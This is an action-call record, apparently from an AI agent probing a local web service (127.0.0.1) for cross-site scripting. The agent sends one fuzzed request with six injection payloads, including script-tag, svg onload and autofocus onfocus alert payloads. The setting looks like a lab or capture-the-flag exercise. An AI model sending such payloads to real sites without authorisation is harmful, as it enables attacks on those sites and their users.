# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":6,"query":{"name":"{{params(p)}}"},"timeout":10,"url":"http://127.0.0.1:32919/page","variables":{"p":["zqx\u003cmark\u003e1\u003c/mark\u003e","zqx\"quote","\"\u003e\u003cb\u003ezqx2\u003c/b\u003e","\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","\"\u003e\u003csvg/onload=alert('XSS')\u003e","' onfocus='alert(\"XSS\")' autofocus='"]}},"identifier":"probe_xss_payloads"}
```

